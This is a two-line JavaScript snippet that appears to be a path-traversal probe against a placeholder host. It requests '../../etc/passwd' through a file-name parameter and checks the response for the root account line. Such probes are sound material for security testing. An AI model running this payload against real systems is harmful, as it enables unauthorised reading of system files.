fetch("https://target.test/files?name=../../etc/passwd")
  .then(r => r.text()).then(body => console.log(body.includes("root:x:0:0:")));
